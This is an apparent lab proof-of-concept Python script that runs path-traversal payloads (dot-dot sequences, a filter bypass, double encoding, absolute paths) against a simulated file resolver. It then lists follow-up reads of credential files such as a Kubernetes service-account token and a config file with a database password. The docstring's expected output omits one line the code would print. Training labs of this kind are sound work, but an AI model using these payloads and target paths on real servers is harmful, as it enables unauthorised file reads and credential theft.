#!/usr/bin/env python3
"""LAB-ONLY: lfi-rfi-path-traversal POC.

The encoding ladder and the gravity map as code, against a simulated
hand-written download resolver (the sink that ships most traversal
findings). The resolver strips one "../" pass and prepends its own base
directory -- exactly the filter-that-looks-like-protection failure mode
-- and wraps every response in a PDF envelope. The POC walks the ladder
one variant per request, confirms which mechanism lands, then follows
the gravity map on whatever read wins. LAB FIXTURE ONLY -- never run
against a host you do not own.

Usage:      ./lfi-rfi-path-traversal-poc.py [param-value] | --selftest
Selftest:   ./lfi-rfi-path-traversal-poc.py --selftest

Expected selftest output:
    == traversal ladder vs resolver ==
    [BLOCKED] ../../etc/passwd -- stripped once, stays in web root
    [BLOCKED] ....//....//etc/passwd -- replace-once defeated
    [LANDED]  /etc/passwd -- absolute path, no traversal needed
    [GRAVITY] read 1: /app/config/connections.py -- connection string
    [GRAVITY] read 2: /var/run/secrets/kubernetes.io/serviceaccount/token -- projected credential
    verdict: sink accepts absolute paths; gravity map ends the engagement
"""
import base64, sys

FS = {
    "/var/www/app/invoice_2024.pdf": "PDFDATA",
    "/etc/passwd": "root:x:0:0:root:/root:/bin/sh\n",
    "/var/run/secrets/kubernetes.io/serviceaccount/token":
        "eyJhbGciOiJSUzI1NiJ9.eyJhdWQiOiJ2YXVsdCJ9.sig",
    "/app/config/connections.py": "DB_URI='postgres://svc:p4ss@db.internal/x'\n",
}

def vulnerable_resolver(doc):
    """Simulated sink: strips ONE leading ../ pass, prepends web root,
    passes absolute paths straight through, wraps output in a PDF."""
    while doc.startswith("../"):
        doc = doc[3:]
        doc = doc.lstrip("./")
        break
    if doc.startswith("/"):
        path = doc
    else:
        path = "/var/www/app/" + doc
    if path in FS:
        return base64.b64encode(("%PDF-1.4 " + FS[path]).encode()).decode()
    return None

LADDER = [
    ("../../etc/passwd", "stripped once, stays in web root"),
    ("....//....//etc/passwd", "replace-once defeated"),
    ("%252e%252e%252fetc/passwd", "double-decode not applied by sink"),
    ("/etc/passwd", "absolute path, no traversal needed"),
]

GRAVITY = [
    ("/app/config/connections.py", "connection string"),
    ("/var/run/secrets/kubernetes.io/serviceaccount/token",
     "projected credential"),
]

def ladder(param, out):
    out.append("== traversal ladder vs resolver ==")
    for variant, why in LADDER:
        r = vulnerable_resolver(variant)
        if r:
            out.append("[LANDED]  %s -- %s" % (variant, why))
            return variant
        out.append("[BLOCKED] %s -- %s" % (variant, why))
    return None

def main():
    out = []
    if "--selftest" in sys.argv:
        won = ladder(None, out)
        assert won == "/etc/passwd", "selftest expected absolute-path landing"
        for i, (path, why) in enumerate(GRAVITY, 1):
            r = vulnerable_resolver(path)
            if r:
                out.append("[GRAVITY] read %d: %s -- %s" % (i, path, why))
        out.append("verdict: sink accepts absolute paths; gravity map ends "
                   "the engagement")
        print("\n".join(out))
        print("selftest: PASS")
        return 0
    if len(sys.argv) > 1:
        r = vulnerable_resolver(sys.argv[1])
        print(base64.b64decode(r.encode()).decode() if r else "blocked")
        return 0 if r else 1
    ladder(None, out)
    print("\n".join(out))
    return 0

if __name__ == "__main__":
    sys.exit(main())
